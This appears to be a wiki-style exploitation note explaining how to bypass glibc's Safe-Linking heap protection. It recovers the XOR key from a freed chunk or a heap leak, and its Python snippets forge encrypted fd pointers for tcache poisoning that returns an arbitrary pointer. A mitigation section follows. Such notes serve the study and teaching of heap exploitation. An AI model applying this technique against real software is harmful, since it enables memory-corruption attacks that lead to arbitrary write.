# safe-linking bypass

> Defeat glibc's Safe-Linking pointer mangling by recovering the position-dependent XOR key — trivially from the first chunk in an empty bin or by computing `addr >> 12` from any heap leak — to forge a valid encrypted `fd` pointer.

## Mechanism

!!! note
    Since glibc 2.32, singly-linked free lists (tcache and fastbins) store their
    `fd` pointer **mangled** so a naive heap overwrite cannot redirect it to an
    arbitrary address. The mangling (Check Point's Safe-Linking) is:

    ```c
    #define PROTECT_PTR(pos, ptr) \
      ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
    #define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
    ```

    where `pos` is the address of the slot that *holds* the pointer and `ptr` is
    the next-chunk pointer. The stored value is `(pos >> 12) ^ ptr`. Because XOR
    is involutive, revealing uses the same operation: `(stored) ^ (pos >> 12) =
    ptr`. The invariant the defender relies on is that `pos >> 12` is the **heap
    page number**, which ASLR randomizes — so an attacker who doesn't know the
    heap base cannot produce a value that decrypts to a chosen target *and*
    passes the added **16-byte alignment check** (the revealed pointer's low 4
    bits must be 0, blocking ~15/16 blind forgeries).

The bypass therefore reduces to **learning the key `pos >> 12`**, i.e. the heap
page number. Safe-Linking only ever raised the bar from "overwrite `fd`" to
"leak the heap, then overwrite `fd`."

## Walkthrough

**Key recovery 1 — the empty-bin freebie.** The *first* chunk freed into an
empty bin has `fd = NULL`, so its stored value is `(pos >> 12) ^ 0 = pos >> 12`
— the key itself. If you can read that freed chunk's first 8 bytes (e.g. a UAF
or out-of-bounds read), you read the key directly:

```python
# free one chunk into an empty tcache, then read its fd field
key = u64(leak_first_qword(freed_chunk))   # == heap_base >> 12
```

**Key recovery 2 — from any heap leak.** Any leaked heap pointer gives the page
number:

```python
key = heap_leak >> 12        # PAGE_SHIFT == 12
```

**Forge a poisoned pointer.** To make the allocator hand back `target`, store the
*encrypted* form, using the address of the slot that will hold it as `pos`:

```python
def protect(pos, ptr):
    return (pos >> 12) ^ ptr          # mirrors PROTECT_PTR

forged = protect(chunk_addr, target)  # chunk_addr = where the fd lives
overwrite_fd(victim_chunk, forged)
```

??? example "End-to-end tcache poisoning under Safe-Linking (glibc >= 2.32)"
    ```python
    a = malloc(0x40); b = malloc(0x40)
    free(b); free(a)                       # tcache: a -> b
    key = heap_leak >> 12                  # recover position key
    # overwrite a's fd so the 2nd malloc returns &target
    edit(a, p64(protect(a_addr, target)))  # encrypted fd
    malloc(0x40)                           # returns a
    win = malloc(0x40)                     # returns target  <-- arbitrary ptr
    ```

!!! warning
    The forged `target` must be **16-byte aligned**, or the
    `malloc(): unaligned tcache chunk detected` check (and fastbin equivalent)
    aborts the process. Align your write target to `0x10`. Also note `pos` is the
    address of the chunk holding `fd`, not the target — using the wrong `pos`
    yields a value that decrypts wrong.

This is the same flow as [tcache-poisoning](tcache-poisoning.md) and
[fastbin-dup](fastbin-dup.md); Safe-Linking just inserts the `protect()` step and
requires a heap [address-leak](address-leak.md).

## Mitigation

- Safe-Linking itself is the mitigation; it is only defeated *given* a heap leak,
  so eliminating info-leak primitives (and randomizing the heap fully) is the
  real defense. See [glibc Safe-Linking](../mitigation/glibc-safe-linking.md).
- The 16-byte alignment check on decrypted pointers blocks blind/partial
  overwrites that don't recover the key.
- Pair with heap layout hardening (guard pages, randomized chunk placement) to
  keep the page number `pos >> 12` secret.

## References

- [Safe-Linking — Eliminating a 20 year-old malloc() exploit primitive (Check Point Research)](https://research.checkpoint.com/2020/safe-linking-eliminating-a-20-year-old-malloc-exploit-primitive/)
- [Safe Linking — ir0nstone notes](https://ir0nstone.gitbook.io/notes/binexp/heap/safe-linking)
